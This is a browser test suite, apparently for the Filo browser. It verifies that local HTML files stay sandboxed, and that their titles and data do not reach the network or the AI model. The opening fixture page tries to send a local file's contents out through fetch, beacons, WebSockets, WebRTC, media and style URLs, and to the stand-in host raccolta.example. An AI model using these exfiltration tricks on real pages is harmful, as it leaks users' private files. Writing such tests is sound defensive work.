  try { const m = await import('./dati.json', { with: { type: 'json' } }); dati = m.default.conto; segna('json', 'LETTO'); } catch (e) { segna('json', 'NO'); }
  const q = encodeURIComponent(dati);
  try { await fetch(SRV + '/fetch?d=' + q, { mode: 'no-cors' }); segna('fetch', 'PARTITO'); } catch (e) { segna('fetch', 'NO'); }
  try { segna('beacon', navigator.sendBeacon(SRV + '/beacon', dati) ? 'ACCODATO' : 'NO'); } catch (e) { segna('beacon', 'NO'); }
  try { new EventSource(SRV + '/eventi?d=' + q); } catch (e) {}
  try { const ws = new WebSocket(SRV.replace('http', 'ws') + '/ws?d=' + q); ws.onopen = () => segna('ws', 'PARTITO'); } catch (e) {}
  const im = new Image(); const imFatto = finito(im, 'img'); im.src = SRV + '/img?d=' + q;
  const css = document.createElement('link'); css.rel = 'stylesheet'; const cssFatto = finito(css, 'css'); css.href = SRV + '/css?d=' + q; document.head.appendChild(css);
  const js = document.createElement('script'); const jsFatto = finito(js, 'js'); js.src = SRV + '/js?d=' + q; document.head.appendChild(js);
  for (const rel of ['preconnect', 'dns-prefetch', 'prefetch']) { const l = document.createElement('link'); l.rel = rel; l.href = SRV + '/' + rel; document.head.appendChild(l); }
  const v = document.createElement('video'); v.src = SRV + '/video?d=' + q; document.body.appendChild(v);
  const f = document.createElement('iframe'); f.src = SRV + '/riquadro?d=' + q; document.body.appendChild(f);
  const st = document.createElement('style'); st.textContent = '@font-face{font-family:x;src:url(' + SRV + '/font)} body{font-family:x;background:url(' + SRV + '/sfondo?d=' + q + ')}'; document.head.appendChild(st);
  try {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${r.udp}' }] });
    pc.createDataChannel('x'); await pc.setLocalDescription(await pc.createOffer()); segna('rtc', 'PROVATO');
  } catch (e) { segna('rtc', 'NO'); }
  const h = new Image(); const hFatto = finito(h, 'imgHttps'); h.src = 'https://raccolta.example/p.png?d=' + q;
  try { await fetch('https://raccolta.example/?d=' + q); segna('fetchHttps', 'PARTITO'); } catch (e) { segna('fetchHttps', 'NO'); }
  await Promise.all([imFatto, cssFatto, jsFatto, hFatto]);
  segna('fine', 1);
});
</script></body>`);
    await home(app);
    const { id, pagina } = await apri(app, join(dir, 'fattura.html'));
    expect(await tm(app, (t, i) => t.tabs.find((x) => x.id === i).view.webContents.getWebRTCIPHandlingPolicy(), id)).toBe('disable_non_proxied_udp');
    const esito = async () => JSON.parse((await pagina.locator('body').getAttribute('data-esito')) || '{}');
    await expect.poll(async () => (await esito()).fine, { timeout: 15_000 }).toBe(1);
    expect(await pagina.evaluate(() => document.getElementById('f').naturalWidth), 'l\'immagine della cartella si vede').toBeGreaterThan(0);
    const e = await esito();
    expect(e, 'la tela, lo stile e i dati della cartella restano chiusi, come in un browser')
      .toMatchObject({ pixel: 'SecurityError', dataurl: 'SecurityError', regole: 'SecurityError', json: 'NO', nota: 'NO' });
    // Un errore eseguito nomina la prima parola della chiave: si chiede il messaggio muto di un browser, intero.
    expect(e.errori.length, 'lo script di chiavi è girato e ha dato errore').toBeGreaterThan(0);
    expect(e.errori.map((m) => m.trim()), 'l\'errore dello script arriva senza testo').toEqual(e.errori.map(() => 'Script error.'));
    expect(e).toMatchObject({ fetch: 'NO', img: 'NO', css: 'NO', js: 'NO', imgHttps: 'NO', fetchHttps: 'NO' });
    expect(e.https, 'immagine e fetch verso https li rifiuta la pagina stessa').toBeGreaterThanOrEqual(2);

    // Il clic dell'utente sul collegamento apre il sito in una scheda normale (#1905.12), col solo indirizzo scritto
    // nella pagina; il salto e la finestra chiesti dallo script dopo il clic non partono.
    await pagina.locator('#web').click({ noWaitAfter: true });
    await pagina.evaluate((s) => { window.open(`${s}/finestra?d=x`); location.href = `${s}/salto?d=x`; }, r.origine);
    // E la sessione stessa non esce, nemmeno a chiederglielo dal main.
    expect(await legge(app, await partizioneDi(app, id), `${r.origine}/main`)).toMatch(/^errore/);
    await expect((await avvisi()).locator('.shell-notif.show', { hasText: 'Le pagine aperte dal computer si mostrano senza rete' })).toBeVisible({ timeout: 8000 });
    await aspetta(2000);
    expect(pagina.url(), 'la scheda resta sul file').toMatch(/fattura\.html$/);
    expect(await schedeFile(app)).toBe(1);
    const richieste = r.arrivi.filter((a) => a.startsWith('http ') || a.startsWith('ws ') || a === 'udp');
    expect(richieste.filter((a) => a !== 'http /favicon.ico'), 'al server arriva solo il collegamento cliccato, senza i dati della pagina')
      .toEqual(['http /collegamento']);
  } finally { r.chiudi(); }
});

test('chiusa la scheda di un file, il titolo non va al modello dell\'archivio né all\'indice né alla ricerca, e la ricerca per parole la trova', async ({ app, openTab }) => {
  test.setTimeout(60_000);
  await app.evaluate(async () => {
    await globalThis.SN_STORAGE.updateSettings({
      useDefaultModels: false,
      apiKeys: { openrouter: 'test-key', tavily: '' },
      models: { ...globalThis.SN_TEST_MODELS.models },
      modelRegistry: { ...globalThis.SN_TEST_MODELS.registry },
    });
    globalThis.__versoIlModello = [];
    globalThis.SN_PROVIDER_OPENROUTER.embed = async ({ texts }) => {
      globalThis.__versoIlModello.push(...texts);
      return { vectors: texts.map(() => [0, 1]) };
    };
    // La home si prepara quando vuole e vede le schede APERTE col titolo, file compreso (TAB APERTE): qui si prova
    // la scheda chiusa, e l'elenco delle aperte si toglie. Se cambia forma il titolo resta, e la prova diventa rossa.
    const senzaAperte = (s) => s.replace(/TAB APERTE\\n[^<]{0,400}<<<DATI_PAGINA>>>[\s\S]*?<<<FINE_DATI_PAGINA>>>/g, 'TAB APERTE');
    globalThis.SN_PROVIDERS.completeWithFallback = async (...a) => {
      globalThis.__versoIlModello.push(senzaAperte(JSON.stringify(a[0] && (a[0].messages || a[0].prompt || a[0]))));
      return { text: '', provider: 'openrouter', model: 'stub', usage: {} };
    };
  });
  const dir = join(cartellaTemporanea('referto-'), 'Documenti');
  mkdirSync(dir, { recursive: true });
  const file = join(dir, 'referto.html');
  writeFileSync(file, '<!doctype html><meta charset="utf-8"><title>Referto esami del sangue di Mario Rossi</title><p>emoglobina</p>');
  await home(app);
  const { id } = await apri(app, file);
  await expect.poll(() => titoloDellaScheda(app, id), { timeout: 10_000 }).toMatch(/Referto/);
  await chiudi(app, id);
  await idInArchivio(app, 'referto.html');
  // Una pagina web entrata dopo: la prova che l'indice in sottofondo è passato.
  await app.evaluate(() => globalThis.SN_ARCHIVED_TABS.archive({ url: 'https://controllo.test/', title: 'Pagina web di controllo' }));
  await expect.poll(() => app.evaluate(() => globalThis.__versoIlModello.join(' | ')), { timeout: 20_000, message: 'l\'indice è passato' }).toMatch(/Pagina web di controllo/);
  expect(await app.evaluate(() => globalThis.__versoIlModello.join(' | ')), 'l\'indice lascia il titolo del file sul computer').not.toMatch(/Mario Rossi/);

  const page = await openTab('filo://newtab/');
  await app.evaluate(() => { globalThis.__versoIlModello = []; });
  const r = await page.evaluate(async () => chrome.runtime.sendMessage({ type: 'search_archived_tabs', query: 'referto esami' }));
  expect((r.results || []).map((x) => x.title), 'la ricerca per parole la trova').toContain('Referto esami del sangue di Mario Rossi');
  expect(await app.evaluate(() => globalThis.__versoIlModello.join(' | ')), 'il riordino della ricerca non la manda al modello').not.toMatch(/Mario Rossi/);
});

// Trascinamento vero sul punto (x, y) della barra, come tests/link-su-scheda.spec.mjs.
async function trascinaSullaFila(shell, url, loc) {
  const b = await loc.boundingBox();
  const [x, y] = [b.x + b.width / 2, b.y + b.height / 2];
  const s = await shell.context().newCDPSession(shell);
  const data = { items: [{ mimeType: 'text/uri-list', data: url }, { mimeType: 'text/plain', data: url }], files: [], dragOperationsMask: 1 };
  for (const type of ['dragEnter', 'dragOver', 'drop']) await s.send('Input.dispatchDragEvent', { type, x, y, data });
  await s.detach().catch(() => {});
}

test('da un file aperto un capitolo della stessa cartella si apre in una scheda nuova da ogni strada, anche trascinato, e uno fuori no', async ({ app, shell, avvisi }) => {
  test.setTimeout(150_000);
  const { dir, file, fuori } = preparaIndice();
  await home(app);
  const homeId = await tm(app, (t) => t.tabs.find((x) => String(x.url).startsWith('filo://newtab'))?.id);
  const { id, pagina: indice } = await apri(app, file, 'Indice');

  // Il capitolo nasce in una scheda sua, vede la foto della cartella dell'indice e ci torna col suo collegamento.
  const strade = [
    [1, 'target', () => indice.locator('#nuova').click()],
    [2, `${CTRL}+clic`, () => indice.locator('#ctrl').click({ modifiers: [CTRL] })],
    [3, 'clic centrale', () => indice.locator('#centrale').click({ button: 'middle' })],
    [4, 'window.open', () => indice.locator('#finestra').click()],
    [5, 'tasto destro', async () => {
      await indice.locator('#destro').click({ button: 'right' });
      await menuDi(indice).scegli('Apri in nuova tab');
    }],
    [6, 'trascinato sul «+»', () => trascinaSullaFila(shell, href(dir, 'capitoli', 'cap6.html'), shell.locator('#tab-new'))],
  ];
  for (const [n, strada, fai] of strade) {
    await attiva(app, id);
    await fai();
    const cid = await schedaDi(app, `cap${n}.html`, `${strada}: il capitolo non si è aperto`);
    expect(cid, `${strada}: una scheda nuova, l'indice resta`).not.toBe(id);
    const cap = await paginaFile(app, cid, `cap${n}.html`);
    await fotoSiVede(cap, `${strada}: la foto della cartella dell'indice si vede`);
    if (n === 1) {
      await attiva(app, cid);
      await cap.locator('#su').click();
      await expect(cap, 'dalla scheda nuova il collegamento all\'indice si segue').toHaveTitle('Indice', { timeout: 8000 });
    }
    await chiudi(app, cid);
  }
  expect(await urlDellaScheda(app, id)).toMatch(/indice\.html$/);

  // Un file fuori dalla cartella resta chiuso, e lo dice; senza un clic la pagina non apre schede, come un sito.
  await attiva(app, id);
  await trascinaSullaFila(shell, href(fuori), shell.locator('#tab-new'));
  const cartelli = await avvisi();
  await expect(cartelli.locator('.shell-notif.show', { hasText: /File del computer bloccato per sicurezza: .*segreto\.html/ })).toBeVisible({ timeout: 8000 });
  await expect(cartelli.locator('.shell-notif', { hasText: /bloccat.*cap\d/ }), 'nessun «bloccato» sui collegamenti che si seguono').toHaveCount(0);
  await indice.evaluate(() => { window.open('capitoli/cap6.html'); });
  await aspetta(1000);
  await indice.locator('#fuori').click();
  await aspetta(1000);
  expect(await schedeFile(app), 'resta il solo indice').toBe(1);

  // «Apri» sull'avviso del popup sì, con la stessa concessione.
  await tm(app, (t, { u, i }) => { t.openBlockedPopup(u, { daScheda: i }); }, { u: new URL('capitoli/cap6.html', indice.url()).href, i: id });
  await fotoSiVede(await paginaFile(app, await schedaDi(app, 'cap6.html', '«Apri» sull\'avviso apre il capitolo'), 'cap6.html'));

  // Trascinato al centro di una scheda, il capitolo si apre lì: sulla home, e su quella da cui parte.
  for (const [scheda, cap] of [[homeId, 'cap2.html'], [id, 'cap1.html']]) {
    await attiva(app, id);
    await trascinaSullaFila(shell, href(dir, 'capitoli', cap), shell.locator(`.tab[data-id="${scheda}"]`));
    await expect.poll(() => urlDellaScheda(app, scheda), { timeout: 10_000, message: `${cap} nella scheda dov'è stato lasciato` }).toMatch(new RegExp(`${cap}$`));
    await fotoSiVede(await paginaFile(app, scheda, cap));
  }
});

test('da un file aperto, una presentazione o una sottocartella della stessa cartella dicono perché non si aprono, da ogni strada; la presentazione va al suo programma, un Word si apre in Filo', async ({ app, avvisi }) => {
  test.setTimeout(90_000);
  const { dir, file } = preparaIndice();
  await home(app);
  const { id, pagina: indice } = await apri(app, file, 'Indice');
  // Gli avvisi che il main manda alla barra, in ordine: ogni strada si giudica dal suo, non da quello rimasto a schermo.
  await app.evaluate(({ BrowserWindow, shell }) => {
    globalThis.__aperti = [];
    shell.openPath = async (p) => { globalThis.__aperti.push(p); return ''; };
    const wc = BrowserWindow.getAllWindows().find((w) => w._filoTabs).webContents;
    globalThis.__avvisiMandati = [];
    const send = wc.send.bind(wc);
    wc.send = (canale, dati, ...resto) => {
      if (canale === 'shell:toast' && dati && dati.text) globalThis.__avvisiMandati.push(dati);
      return send(canale, dati, ...resto);
    };
  });
  // Col mouse e coi punti presi prima, e il clic semplice per ultimo: dopo, un locator della pagina aspetterebbe per
  // sempre la navigazione che il main ha fermato.
  const punti = {};
  for (const sel of ['#diapo', '#word', '#capitoli', '#privata']) {
    const b = await indice.locator(sel).boundingBox();
    punti[sel] = [b.x + b.width / 2, b.y + b.height / 2];
  }
  const clic = (sel, opzioni) => indice.mouse.click(...punti[sel], opzioni);
  const strade = {
    'tasto destro': async (sel) => { await clic(sel, { button: 'right' }); await menuDi(indice).scegli('Apri in nuova tab'); },
    [`${CTRL}+clic`]: async (sel) => { await indice.keyboard.down(CTRL); try { await clic(sel); } finally { await indice.keyboard.up(CTRL); } },
    'clic centrale': (sel) => clic(sel, { button: 'middle' }),
    clic: (sel) => clic(sel),
  };
  const DIAPO = /^Questo tipo di file non si mostra in una scheda: .*spese\.pptx$/m;
  const CARTELLA = /^È una cartella, non un file: .*capitoli/m;
  const prova = async (sel, strada, atteso) => {
    await attiva(app, id);
    const arrivati = [];
    await strade[strada](sel);
    await expect.poll(async () => { arrivati.push(...await app.evaluate(() => globalThis.__avvisiMandati.splice(0))); return arrivati.map((a) => a.text).join('\n'); },
      { timeout: 8000, message: `${sel}, ${strada}: l'avviso dice il perché vero` }).toMatch(atteso);
    return arrivati;
  };
  const righe = [['#diapo', 'tasto destro'], ['#diapo', `${CTRL}+clic`], ['#diapo', 'clic centrale'], ['#capitoli', 'clic centrale'], ['#diapo', 'clic'], ['#capitoli', 'clic']];
  for (const [sel, strada] of righe) {
    const arrivati = await prova(sel, strada, sel === '#diapo' ? DIAPO : CARTELLA);
    expect(arrivati.filter((a) => /bloccat/.test(a.text)), `${sel}, ${strada}: niente «bloccato per sicurezza»`).toEqual([]);
    expect((arrivati.at(-1).opts?.actions || []).map((a) => a.label), 'solo la presentazione ha un programma da offrire').toEqual(sel === '#diapo' ? ['Apri col suo programma'] : []);
  }
  expect(await schedeFile(app), 'nessuna scheda nuova').toBe(1);
  await (await avvisi()).locator('.shell-notif.show', { hasText: /spese\.pptx/ }).last().locator('.shell-notif-action', { hasText: 'Apri col suo programma' }).click();
  await expect.poll(() => app.evaluate(() => globalThis.__aperti), { timeout: 8000, message: 'la presentazione va al suo programma' }).toEqual([join(dir, 'spese.pptx')]);

  // Una cartella nascosta resta chiusa: lì il perché è proprio la sicurezza.
  const nascosta = await prova('#privata', 'clic', /File del computer bloccato per sicurezza: .*conti\.docx/);
  expect(nascosta.at(-1).opts?.actions).toBeUndefined();

  await attiva(app, id);
  await clic('#word');
  await expect.poll(() => tm(app, (t) => t.tabs.some((x) => /^filo:\/\/documento\//.test(x.url || '') && x.title === 'lettera.docx')),
    { timeout: 10_000, message: 'il Word si apre nella sua pagina' }).toBe(true);
  expect(await app.evaluate(() => globalThis.__aperti), 'il Word non va al suo programma').toHaveLength(1);
});

// #1905.3 — col report locale davanti, «questa pagina» è lui, non l'ultimo sito guardato.
test('col report locale davanti Filo lo legge com\'è a schermo, e «salvala per dopo» o «da un altro paese» non toccano il sito guardato prima', async ({ app, testServer }) => {
  test.setTimeout(60_000);
  const { dir } = preparaReport();
  const file = join(dir, 'vendite.html');
  writeFileSync(file, `<!doctype html><meta charset="utf-8"><title>Vendite</title><h1>Vendite di novembre</h1><p id="n">calcolo…</p>
<script>document.getElementById('n').textContent = 'Fatturato totale ' + (4000 + 217) + ' euro';</script>`);
  await app.evaluate(async () => globalThis.SN_STORAGE.updateSettings({ proxy: { datacenter: 'socks5://127.0.0.1:9', bypass: '<-loopback>' } }));
  const page = await home(app);
  const sito = await tm(app, (t, u) => t.openTab(u, { activate: true }), testServer.html('<title>Sito di prima</title><p>sito</p>'));
  const { id } = await apri(app, file, 'Vendite');
  await allaHome(app);

  await modelloFinto(app, [
    { toolCalls: [{ id: 'l1', name: 'LEGGI_PAGINA', arguments: JSON.stringify({ url: href(file) }) }] },
    { text: 'Il fatturato è di 4217 euro.' },
  ]);
  await chiedi(page, 'riassumimi la pagina che ho aperto');
  await expect.poll(async () => JSON.stringify(await chiamateAlModello(app)), { timeout: 15_000, message: 'il modello riceve il testo che lo script ha scritto' }).toContain('Fatturato totale 4217 euro');
  await ripristina(app);

  // Per numero, come la vede il modello in TAB APERTE, e col percorso com'era incollato, senza l'OK dei dati verso un sito.
  const scheda = await tm(app, (t, i) => t.tabs.findIndex((x) => x.id === i) + 1, id);
  for (const quale of [{ scheda }, { url: file }]) {
    const r = await execAction(app, { type: 'LEGGI_PAGINA', ...quale }, { parole: `cosa dice ${file}?` });
    expect(r.needsConfirm, JSON.stringify(quale)).toBeFalsy();
    expect(r.output, JSON.stringify(quale)).toMatchObject({ ok: true, fonte: 'scheda' });
    expect(r.output.testo).toContain('Fatturato totale 4217 euro');
  }
  // Un file che non è aperto in una scheda non si legge così: niente disco, niente rete.
  const nonAperto = await execAction(app, { type: 'LEGGI_PAGINA', url: href(dir, 'pagina2.html') }, { parole: 'leggi' });
  expect(nonAperto.output).toMatchObject({ ok: false, errore: 'file' });

  const salva = await execAction(app, { type: 'SALVA_PER_DOPO' }, { parole: 'salvala per dopo' });
  expect(salva.executed).toBeFalsy();
  expect(salva.output.error).toMatch(/file del computer/);
  await attiva(app, id);
  const paese = await execAction(app, { type: 'PROXY_TAB', country: 'fr' }, { parole: 'aprila dalla Francia' });
  expect(paese.executed).toBeFalsy();
  expect(paese.output).toMatchObject({ proxy: 'no_web_tab' });
  expect(await tm(app, (t) => t.tabs.filter((x) => x.proxyCountry || x.proxy).length), 'né il file né il sito di prima escono da un altro paese').toBe(0);

  // Alt+S segue la stessa regola (#2371.1): la lista non riaprirebbe un file, quindi avvisa e la scheda resta.
  await app.evaluate(({ BrowserWindow }) => {
    const w = BrowserWindow.getAllWindows().find((x) => x._filoTabs);
    globalThis.__avvisi = [];
    const vera = w.webContents.send.bind(w.webContents);
    w.webContents.send = (canale, dati, ...r) => { if (canale === 'shell:toast') globalThis.__avvisi.push(dati.text); return vera(canale, dati, ...r); };
    globalThis.__filoShortcuts.dispatch('save-for-later', w);
  });
  await expect.poll(() => app.evaluate(() => globalThis.__avvisi), { timeout: 8_000 }).toContain('Per dopo si salvano solo le pagine web: questa resta aperta');
  expect(await app.evaluate(async () => (await globalThis.SN_SAVED_PAGES.list()).length)).toBe(0);
  expect(await tm(app, (t) => t.tabs.map((x) => x.id)), 'il report e il sito restano aperti').toEqual(expect.arrayContaining([id, sito]));
  const barra = await barraPage(app);
  await comandaBarra(app, 'clic');
  await pannelloFermo(barra);
  await expect(barra.locator('#nav .ico[data-id="saveForLater"]')).toHaveAttribute('data-sugg', 'Per dopo si salvano solo le pagine web', { timeout: 8_000 });
});

// #1905.11, #2886.2 — la scheda riaperta di un file tiene la cronologia e la cartella da cui leggeva (pila, archivio,
// sessione), e sul web non porta con sé il permesso di leggere i file.
test('riaperto con Ctrl+Shift+T o al riavvio, il file vede ancora la sua cartella e Indietro torna all\'indice, anche passando dal web', async ({ app, testServer }) => {
  test.setTimeout(150_000);
  const { file } = preparaIndice();
  await home(app);
  const { id, pagina: indice } = await apri(app, file, 'Indice');
  const riaperta = async (fine, message) => {
    const r = await schedaDi(app, fine, message);
    await attiva(app, r);
    const p = await paginaFile(app, r, fine);
    await fotoSiVede(p, message);
    return { id: r, pagina: p };
  };

  // Un capitolo seguito nella stessa scheda, poi chiusa e riaperta.
  await indice.locator('#ctrl').click();
  await expect.poll(() => schedaFile(app, 'cap2.html'), { timeout: 10_000 }).toBe(id);
  await sgombera(app);
  await riapri(app);
  const cap2 = await riaperta('cap2.html', 'dalla pila');
  await tm(app, (t, i) => { t.goBack(i); }, cap2.id);
  const ind = await riaperta('indice.html', 'Indietro riporta all\'indice');

  // Un capitolo in una scheda nuova: dall'archivio, come dopo un riavvio, e dalla sessione salvata.
  await ind.pagina.locator('#nuova').click();
  await chiudi(app, (await riaperta('cap1.html', 'nella scheda nuova')).id);
  const arch = await idInArchivio(app, 'cap1.html');
  await tm(app, (t, a) => { t._pilaChiuse().dimentica([a]); }, arch);
  await riapri(app);
  await riaperta('cap1.html', 'dall\'archivio');
  const stato = await tm(app, (t) => t.sessionState());
  await sgombera(app);
  await sessione(app, stato);
  await riaperta('cap1.html', 'dalla sessione');

  // Dal file a un sito, chiusa e riaperta: sul web niente permesso, Indietro ridà solo quello del file.
  await sgombera(app);
  const sito = testServer.html('<!doctype html><title>Sul web</title><p>web</p>');
  const passata = await apri(app, file, 'Indice');
  await tm(app, (t, a) => { t.navigate(a.id, a.sito); }, { id: passata.id, sito });
  await expect.poll(() => urlDellaScheda(app, passata.id), { timeout: 10_000 }).toBe(sito);
  await chiudi(app, passata.id);
  await riapri(app);
  let r = null;
  await expect.poll(async () => (r = ((await schedeSul(app, sito))[0] || {}).id), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, r);
  expect(await tm(app, (t, i) => t.tabs.find((x) => x.id === i)._fileConcesso || null, r), 'sul web la scheda non legge file').toBeNull();
  await tm(app, (t, i) => { t.goBack(i); }, r);
  expect((await riaperta('indice.html', 'Indietro dal web torna al file')).id).toBe(r);
});

// #1905.12, #1905.13, #2886.2 — i collegamenti a un sito, dalla pagina e da una sua cornice.
test('in una pagina del computer il clic su un collegamento a un sito lo apre in una scheda normale, anche da una cornice; senza clic niente, e la cornice non si legge', async ({ app, testServer }) => {
  test.setTimeout(90_000);
  const sito = testServer.html('<!doctype html><title>Il sito vero</title><p>sito</p>');
  const altro = testServer.html('<!doctype html><title>Da solo</title><p>no</p>');
  const radice = cartellaTemporanea('collegamenti-');
  const dir = join(radice, 'salvata');
  mkdirSync(dir, { recursive: true });
  mkdirSync(join(radice, 'altrove'), { recursive: true });
  writeFileSync(join(radice, 'altrove', 'fuori.html'), '<!doctype html><title>Fuori</title><p>FUORI</p>');
  writeFileSync(join(dir, 'menu.html'), `<!doctype html><meta charset="utf-8"><title>Menu</title><p style="margin:20px"><a id="sito" href="${sito}?n=3">sito del progetto</a></p>`);
  const file = join(dir, 'collegamenti.html');
  writeFileSync(file, `<!doctype html><meta charset="utf-8"><title>Pagina salvata</title>
    <p><a id="sito" href="${sito}?n=1">vai al sito</a></p><p><a id="nuova" href="${sito}?n=2" target="_blank">in una nuova</a></p>
    <iframe id="f" src="menu.html" width="500" height="160" style="border:0"></iframe>
    <iframe id="g" src="${href(radice, 'altrove', 'fuori.html')}" width="400" height="120"></iframe>`);
  await home(app);
  const { id, pagina } = await apri(app, file, 'Pagina salvata');
  const cornice = () => pagina.frames().find((f) => f.url().endsWith('menu.html'));
  const nellaCornice = async () => { const f = cornice(); return f ? f.evaluate(() => document.body.innerText).catch(() => '') : ''; };
  await expect.poll(nellaCornice, { timeout: 10_000, message: 'la cornice mostra la pagina accanto' }).toContain('sito del progetto');
  const testi = await tm(app, async (t, i) => {
    const out = [];
    for (const f of t.tabs.find((x) => x.id === i).view.webContents.mainFrame.frames) { try { out.push(await f.executeJavaScript('document.body ? document.body.innerText : ""')); } catch (_) {} }
    return out.join(' | ');
  }, id);
  expect(testi, 'la pagina fuori dalla cartella resta chiusa').not.toContain('FUORI');
  expect(await pagina.evaluate(() => { try { const d = document.getElementById('f').contentDocument; return d ? d.body.innerText : null; } catch (_) { return null; } }), 'la pagina non legge la cornice').toBeNull();

  // Coi punti presi prima: il salto fermato lascia Playwright in attesa di una navigazione, il mouse non aspetta.
  const punti = [];
  for (const [n, loc] of [[2, pagina.locator('#nuova')], [1, pagina.locator('#sito')], [3, cornice().locator('#sito')]]) {
    const b = await loc.boundingBox();
    punti.push([n, b.x + b.width / 2, b.y + b.height / 2]);
  }
  for (const [n, x, y] of punti) {
    await attiva(app, id);
    await aspetta(1500);
    await pagina.mouse.click(x, y);
    let aperte = [];
    await expect.poll(async () => (aperte = await schedeSul(app, `${sito}?n=${n}`)).length, { timeout: 10_000, message: `il clic ${n} apre il sito` }).toBe(1);
    expect(aperte[0].id, 'in una scheda nuova: il file resta').not.toBe(id);
    expect(String(aperte[0].file || ''), 'fuori dalla sessione del file').not.toMatch(/file-del-computer/);
    expect(await schedaFile(app, 'collegamenti.html')).toBe(id);
  }
  await expect.poll(nellaCornice, { timeout: 10_000, message: 'la cornice torna sul suo menu, non su una pagina d\'errore' }).toContain('sito del progetto');

  // Passato il clic, né la cornice né la pagina portano da sole da qualche parte.
  await attiva(app, id);
  await aspetta(1500);
  await cornice().evaluate((u) => { location.href = u; }, altro).catch(() => {});
  await aspetta(1500);
  await pagina.evaluate((u) => { window.open(u); setTimeout(() => { location.href = u; }, 50); }, altro);
  await aspetta(1500);
  expect(await schedeSul(app, altro), 'senza clic nessuna scheda').toEqual([]);
  expect(await schedaFile(app, 'collegamenti.html'), 'e la scheda resta sul file').toBe(id);
});

// #1905.14, #2886.2 — una pagina senza titolo suo si chiama col nome del file com'è, non codificato.
test('una pagina del computer senza titolo ha il nome del file sulla linguetta e nell\'archivio, anche prima di caricarsi al riavvio', async ({ app }) => {
  test.setTimeout(60_000);
  const dir = join(cartellaTemporanea('titoli-'), 'note');
  mkdirSync(dir, { recursive: true });
  await home(app);
  const nomi = ['Fattura #12.html', 'lista della spesa.html', 'sconto 50%.html'];
  const titoli = () => tm(app, (t) => t.tabs.filter((x) => /^file:/.test(x.url || '')).map((x) => x.title));
  for (const [i, nome] of nomi.entries()) {
    writeFileSync(join(dir, nome), '<!doctype html><p>niente titolo</p>');
    expect((await execAction(app, { type: 'NAVIGA', url: join(dir, nome) }, { parole: `apri ${join(dir, nome)}` })).executed).toBe(true);
    await expect.poll(() => schedeFile(app), { timeout: 10_000 }).toBe(i + 1);
  }
  await expect.poll(titoli, { timeout: 8000, message: 'sulla linguetta' }).toEqual(nomi);
  const elenco = await app.evaluate(async () => globalThis.chrome.tabs.query({}));
  expect(elenco.map((t) => t.title), 'l\'elenco delle schede che Filo vede').toEqual(expect.arrayContaining(nomi));
  const stato = await tm(app, (t) => t.sessionState());
  await sgombera(app);
  await expect.poll(() => app.evaluate(async () => (await globalThis.SN_ARCHIVED_TABS.listMeta())
    .filter((x) => /^file:/.test(String(x.url || ''))).map((x) => x.title).sort()), { timeout: 8000, message: 'nell\'archivio' }).toEqual([...nomi].sort());

  stato.activeIndex = stato.tabs.findIndex((u) => !/^file:/.test(u));
  await sessione(app, stato);
  expect((await titoli()).sort(), 'col nome del file, prima di caricarsi').toEqual([...nomi].sort());
});
